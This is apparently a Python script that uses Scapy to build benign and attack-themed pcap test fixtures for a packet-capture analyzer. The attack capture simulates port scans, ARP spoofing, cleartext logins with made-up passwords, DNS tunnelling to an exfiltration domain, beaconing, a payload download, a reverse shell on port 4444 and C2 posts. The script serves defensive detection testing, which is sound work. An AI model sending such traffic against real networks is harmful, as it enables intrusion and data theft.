#!/usr/bin/env python3
"""Generate the pcap-analyzer example and test captures with Scapy.

Scapy is only needed to *regenerate* these files (pip install scapy). The
analyzer itself never uses it, so the captures double as an independent
check that our hand-written parser reads real pcap/pcapng output correctly.

    python3 tools/make_pcap_fixtures.py
"""

import base64
import random
import struct
from pathlib import Path

from scapy.all import (ARP, DNS, DNSQR, DNSRR, ICMP, IP, TCP, UDP, CookedLinux, Dot1Q, Ether,
                       IPv6, Raw, wrpcap)
from scapy.utils import PcapNgWriter

ROOT = Path(__file__).resolve().parents[1]
EX = ROOT / "skills/pcap-analyzer/examples"
FIX = ROOT / "tests/fixtures/pcap"
rnd = random.Random(1337)

GW_MAC, PC_MAC, ATT_MAC, SRV_MAC = ("00:11:22:33:44:01", "00:11:22:33:44:50",
                                    "66:66:66:66:66:66", "00:11:22:33:44:10")
T0 = 1_765_000_000.0


class Clock:
    def __init__(self):
        self.t = T0

    def __call__(self, dt=0.01):
        self.t += dt
        return self.t


def stamp(pkts, clock, dt=0.01):
    for p in pkts:
        p.time = clock(dt)
    return pkts


def eth(src=PC_MAC, dst=GW_MAC):
    return Ether(src=src, dst=dst)


def tcp_session(cli, srv, sport, dport, client_msgs, server_msgs=(), cmac=PC_MAC, smac=GW_MAC):
    """3-way handshake, alternating payloads, FIN."""
    seq, ack = 1000, 5000
    out = [eth(cmac, smac) / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="S", seq=seq),
           eth(smac, cmac) / IP(src=srv, dst=cli) / TCP(sport=dport, dport=sport, flags="SA",
                                                        seq=ack, ack=seq + 1),
           eth(cmac, smac) / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="A",
                                                        seq=seq + 1, ack=ack + 1)]
    seq += 1
    ack += 1
    server_msgs = list(server_msgs)
    for i, m in enumerate(client_msgs):
        if i < len(server_msgs) and server_msgs[i] is not None:
            out.append(eth(smac, cmac) / IP(src=srv, dst=cli) /
                       TCP(sport=dport, dport=sport, flags="PA", seq=ack, ack=seq) / Raw(server_msgs[i]))
            ack += len(server_msgs[i])
        out.append(eth(cmac, smac) / IP(src=cli, dst=srv) /
                   TCP(sport=sport, dport=dport, flags="PA", seq=seq, ack=ack) / Raw(m))
        seq += len(m)
    for m in server_msgs[len(client_msgs):]:
        out.append(eth(smac, cmac) / IP(src=srv, dst=cli) /
                   TCP(sport=dport, dport=sport, flags="PA", seq=ack, ack=seq) / Raw(m))
        ack += len(m)
    out.append(eth(cmac, smac) / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="FA",
                                                            seq=seq, ack=ack))
    return out


def client_hello(sni: str) -> bytes:
    name = sni.encode()
    sni_ext = struct.pack("!HHHBH", 0, len(name) + 5, len(name) + 3, 0, len(name)) + name
    exts = sni_ext
    body = (b"\x03\x03" + bytes(32) + b"\x00" + b"\x00\x02\x13\x01" + b"\x01\x00" +
            struct.pack("!H", len(exts)) + exts)
    hs = b"\x01" + struct.pack("!I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs


def dns_pair(cli, q, answer=None, rcode=0, qtype="A", dns_ip="10.0.0.1"):
    tid = rnd.randint(1, 65535)
    sport = rnd.randint(30000, 60000)
    qp = eth() / IP(src=cli, dst=dns_ip) / UDP(sport=sport, dport=53) / DNS(
        id=tid, rd=1, qd=DNSQR(qname=q, qtype=qtype))
    an = DNSRR(rrname=q, type="A", rdata=answer) if answer else None
    rp = eth(GW_MAC, PC_MAC) / IP(src=dns_ip, dst=cli) / UDP(sport=53, dport=sport) / DNS(
        id=tid, qr=1, rd=1, ra=1, rcode=rcode, qd=DNSQR(qname=q, qtype=qtype), an=an)
    return [qp, rp]


def normal_office():
    c = Clock()
    pkts = []
    pc = "10.0.0.50"
    pkts += stamp([eth(PC_MAC, "ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=PC_MAC, psrc=pc, pdst="10.0.0.1"),
                   eth(GW_MAC, PC_MAC) / ARP(op=2, hwsrc=GW_MAC, psrc="10.0.0.1", hwdst=PC_MAC,
                                             pdst=pc)], c)
    sites = [("www.wikipedia.org", "185.15.59.224"), ("github.com", "140.82.121.4"),
             ("mail.google.com", "142.250.74.37"), ("www.bbc.co.uk", "151.101.0.81"),
             ("outlook.office365.com", "52.97.146.194")]
    for name, ip in sites:
        pkts += stamp(dns_pair(pc, name, ip), c, 0.02)
        pkts += stamp(tcp_session(pc, ip, rnd.randint(40000, 60000), 443,
                                  [client_hello(name), b"\x17\x03\x03\x00\x20" + bytes(32)],
                                  [None, b"\x17\x03\x03\x00\x40" + bytes(64)]), c, 0.03)
    for path in ("/", "/static/app.js", "/static/site.css", "/img/logo.png"):
        req = (f"GET {path} HTTP/1.1\r\nHost: intranet.example.local\r\n"
               f"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n\r\n").encode()
        resp = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 5\r\n\r\nhello"
        pkts += stamp(tcp_session(pc, "10.0.0.10", rnd.randint(40000, 60000), 80, [req], [None, resp],
                                  smac=SRV_MAC), c, 0.02)
    pkts += stamp([eth() / IP(src=pc, dst="10.0.0.1") / ICMP(type=8),
                   eth(GW_MAC, PC_MAC) / IP(src="10.0.0.1", dst=pc) / ICMP(type=0)], c)
    pkts += stamp([eth() / IP(src=pc, dst="162.159.200.1") / UDP(sport=123, dport=123) / Raw(b"\x23" + bytes(47))
                   for _ in range(8)], c, 64)
    pkts += stamp(tcp_session(pc, "10.0.0.10", 51000, 22, [b"SSH-2.0-OpenSSH_9.6\r\n", bytes(200)],
                              [b"SSH-2.0-OpenSSH_9.6\r\n"], smac=SRV_MAC), c)
    return pkts


def attack_lab():
    c = Clock()
    pkts = []
    pc, att, srv = "10.0.0.50", "10.0.0.66", "10.0.0.10"

    # 1. SYN port scan from the attacker: ports 1-100, 22 and 80 open
    for port in range(1, 101):
        pkts.append(eth(ATT_MAC, SRV_MAC) / IP(src=att, dst=srv) / TCP(sport=61000, dport=port, flags="S"))
        flags = "SA" if port in (22, 80) else "RA"
        pkts.append(eth(SRV_MAC, ATT_MAC) / IP(src=srv, dst=att) / TCP(sport=port, dport=61000, flags=flags))
    stamp(pkts, c, 0.001)

    # 2. ping sweep
    pkts += stamp([eth(ATT_MAC, "ff:ff:ff:ff:ff:ff") / IP(src=att, dst=f"10.0.0.{h}") / ICMP(type=8)
                   for h in range(100, 115)], c, 0.005)

    # 3. ARP spoofing: attacker claims the gateway
    pkts += stamp([eth(GW_MAC, PC_MAC) / ARP(op=2, hwsrc=GW_MAC, psrc="10.0.0.1", hwdst=PC_MAC, pdst=pc),
                   eth(ATT_MAC, PC_MAC) / ARP(op=2, hwsrc=ATT_MAC, psrc="10.0.0.1", hwdst=PC_MAC, pdst=pc),
                   eth(ATT_MAC, PC_MAC) / ARP(op=2, hwsrc=ATT_MAC, psrc="10.0.0.1", hwdst=PC_MAC, pdst=pc)], c)

    # 4. cleartext logins
    pkts += stamp(tcp_session(pc, srv, 50021, 21, [b"USER bob\r\n", b"PASS hunter2\r\n"],
                              [b"220 FTP ready\r\n", b"331 Password required\r\n", b"230 OK\r\n"],
                              smac=SRV_MAC), c)
    telnet = [b"\xff\xfd\x18\xff\xfb\x1f", b"a", b"d", b"m", b"i", b"n", b"\r\n",
              b"p", b"4", b"s", b"s", b"\r\n", b"ls\r\n"]
    pkts += stamp(tcp_session(pc, srv, 50023, 23, telnet, [b"\xff\xfb\x01login: "], smac=SRV_MAC), c)
    pkts += stamp(tcp_session(pc, srv, 50110, 110, [b"USER carol\r\n", b"PASS winter2026\r\n"],
                              [b"+OK POP3\r\n", b"+OK\r\n"], smac=SRV_MAC), c)
    pkts += stamp(tcp_session(pc, srv, 50143, 143, [b"a1 LOGIN alice \"S3cret!\"\r\n"],
                              [b"* OK IMAP4 ready\r\n"], smac=SRV_MAC), c)
    pkts += stamp(tcp_session(pc, srv, 50025, 25, [b"EHLO pc\r\n", b"AUTH LOGIN\r\n",
                                                   base64.b64encode(b"dave") + b"\r\n",
                                                   base64.b64encode(b"Passw0rd") + b"\r\n"],
                              [b"220 mail\r\n", b"250 OK\r\n", b"334 VXNlcm5hbWU6\r\n",
                               b"334 UGFzc3dvcmQ6\r\n"], smac=SRV_MAC), c)
    pkts += stamp(tcp_session(pc, srv, 50587, 587, [b"AUTH PLAIN " +
                                                    base64.b64encode(b"\x00erin\x00qwerty7") + b"\r\n"],
                              [b"220 mail\r\n"], smac=SRV_MAC), c)
    basic = base64.b64encode(b"admin:router123").decode()
    pkts += stamp(tcp_session(pc, "10.0.0.254", 50080, 80, [
        f"GET /admin HTTP/1.1\r\nHost: 10.0.0.254\r\nAuthorization: Basic {basic}\r\n\r\n".encode()]), c)
    pkts += stamp(tcp_session(pc, srv, 50081, 80, [
        b"POST /login.php HTTP/1.1\r\nHost: portal.example.local\r\nContent-Type: "
        b"application/x-www-form-urlencoded\r\n\r\nusername=frank&password=Summer2026%21"],
                              smac=SRV_MAC), c)
    snmp = bytes.fromhex("302902010004067075626c6963a01c0204000004d2020100020100300e300c06082b060102010105000500")
    pkts += stamp([eth() / IP(src=pc, dst="10.0.0.1") / UDP(sport=50161, dport=161) / Raw(snmp)], c)

    # 5. DNS tunnelling and DGA-like failures
    for _ in range(40):
        chunk = "".join(rnd.choice("0123456789abcdef") for _ in range(48))
        pkts += stamp(dns_pair(pc, f"{chunk}.exfil-tunnel.net", "198.51.100.53", qtype="TXT"), c, 0.05)
    for _ in range(15):
        dga = "".join(rnd.choice("bcdfghjklmnpqrstvwxz") for _ in range(14)) + ".com"
        pkts += stamp(dns_pair(pc, dga, rcode=3), c, 0.05)

    # 6. beaconing every ~30 s to a public IP
    for k in range(8):
        c(30 + rnd.uniform(-0.8, 0.8))
        pkts += stamp(tcp_session(pc, "203.0.113.80", 52000 + k, 8443, [b"\x00\x01ping"],
                                  [b"\x00\x02pong"]), c, 0.01)

    # 7. executable download, reverse shell, C2 token posted to two sites
    pkts += stamp(dns_pair(pc, "cdn-update.xyz", "198.51.100.7"), c)
    pkts += stamp(tcp_session(pc, "198.51.100.7", 53000, 80,
                              [b"GET /update/payload.exe HTTP/1.1\r\nHost: cdn-update.xyz\r\n\r\n"],
                              [None, b"HTTP/1.1 200 OK\r\nContent-Type: application/x-msdownload\r\n\r\n"
                                     b"MZ\x90\x00" + bytes(200)]), c)
    pkts += stamp(tcp_session(pc, "198.51.100.66", 53100, 4444, [
        b"Microsoft Windows [Version 10.0.19045.3803]\r\n(c) Microsoft Corporation. All rights "
        b"reserved.\r\n\r\nC:\\Users\\bob>"], [b"whoami\r\n"]), c)
    for host in ("hacked-blog-one.com", "another-victim-site.org"):
        pkts += stamp(tcp_session(pc, "198.51.100.90", rnd.randint(53200, 53300), 80, [
            f"POST /wp/x7Kq2.php?id=a8f3k29xq7z1 HTTP/1.1\r\nHost: {host}\r\nContent-Type: "
            f"application/x-www-form-urlencoded\r\n\r\nd=1".encode()]), c)

    # 8. a 60 KB upload to the Internet (tests use a tiny --upload-mb threshold)
    pkts += stamp(tcp_session(pc, "203.0.113.99", 54000, 443, [bytes(1200)] * 50), c, 0.001)
    return pkts


def main():
    EX.mkdir(parents=True, exist_ok=True)
    FIX.mkdir(parents=True, exist_ok=True)
    office, attack = normal_office(), attack_lab()
    w = PcapNgWriter(str(EX / "normal-office.pcapng"))
    for p in office:
        w.write(p)
    w.close()
    wrpcap(str(EX / "attack-lab.pcap"), attack)

    # format variants of the attack capture
    wrpcap(str(FIX / "attack-nanosecond.pcap"), attack, nano=True)
    wrpcap(str(FIX / "attack-bigendian.pcap"), attack, endianness=">")
    vlan = []
    for p in attack:
        q = p.copy()
        if Ether in q:
            payload, et = q[Ether].payload, q[Ether].type
            q = Ether(src=q.src, dst=q.dst) / Dot1Q(vlan=20, type=et) / payload
            q.time = p.time
        vlan.append(q)
    wrpcap(str(FIX / "attack-vlan.pcap"), vlan)
    sll = []
    for p in attack:
        if IP in p:
            q = CookedLinux(pkttype=0, lladdrtype=1, lladdrlen=6, src=b"\x00" * 8, proto=0x0800) / p[IP]
            q.time = p.time
            sll.append(q)
    wrpcap(str(FIX / "attack-linux-cooked.pcap"), sll)
    raw = []
    for p in attack:
        if IP in p:
            q = p[IP].copy()
            q.time = p.time
            raw.append(q)
    wrpcap(str(FIX / "attack-rawip.pcap"), raw, linktype=101)
    v6 = []
    c = Clock()
    for port in range(1, 41):
        v6.append(Ether() / IPv6(src="2001:db8::66", dst="2001:db8::10") / TCP(sport=61000, dport=port, flags="S"))
        v6.append(Ether() / IPv6(src="2001:db8::10", dst="2001:db8::66") / TCP(sport=port, dport=61000, flags="RA"))
    v6 += tcp_session("10.9.9.9", "10.9.9.10", 50021, 21, [b"USER v6user\r\n", b"PASS v6pass\r\n"])
    stamp(v6, c, 0.001)
    wrpcap(str(FIX / "ipv6-scan.pcap"), v6)
    # ARP poisoning seen only through its effect: Internet traffic switches to the
    # attacker's MAC, and that MAC speaks ARP as two different IPs.
    c = Clock()
    mitm = [eth(ATT_MAC, "ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=ATT_MAC, psrc="10.0.0.66", pdst="10.0.0.50"),
            eth(ATT_MAC, PC_MAC) / ARP(op=2, hwsrc=ATT_MAC, psrc="10.0.0.1", hwdst=PC_MAC, pdst="10.0.0.50")]
    for k in range(10):
        src_mac = GW_MAC if k < 5 else ATT_MAC
        mitm.append(Ether(src=src_mac, dst=PC_MAC) / IP(src="93.184.215.14", dst="10.0.0.50") /
                    TCP(sport=443, dport=50000, flags="A"))
    stamp(mitm, c, 0.1)
    wrpcap(str(FIX / "arp-mitm-gateway.pcap"), mitm)
    # Local IPv6 hosts using documentation addresses must not look like the Internet
    doc6 = [Ether(src=f"00:00:00:00:00:{k:02x}", dst=PC_MAC) /
            IPv6(src=f"2001:db8::{k}", dst="2001:db8::50") / UDP(sport=5000, dport=5000) for k in range(1, 9)]
    stamp(doc6, c, 0.1)
    wrpcap(str(FIX / "ipv6-documentation-lan.pcap"), doc6)
    (FIX / "truncated.pcap").write_bytes((EX / "attack-lab.pcap").read_bytes()[:5000])
    (FIX / "not-a-capture.pcap").write_bytes(b"hello, this is not a capture file at all\n" * 3)
    for f in sorted(list(EX.glob("*.pcap*")) + list(FIX.glob("*"))):
        print(f"{f.relative_to(ROOT)}  {f.stat().st_size // 1024} KB")


if __name__ == "__main__":
    main()
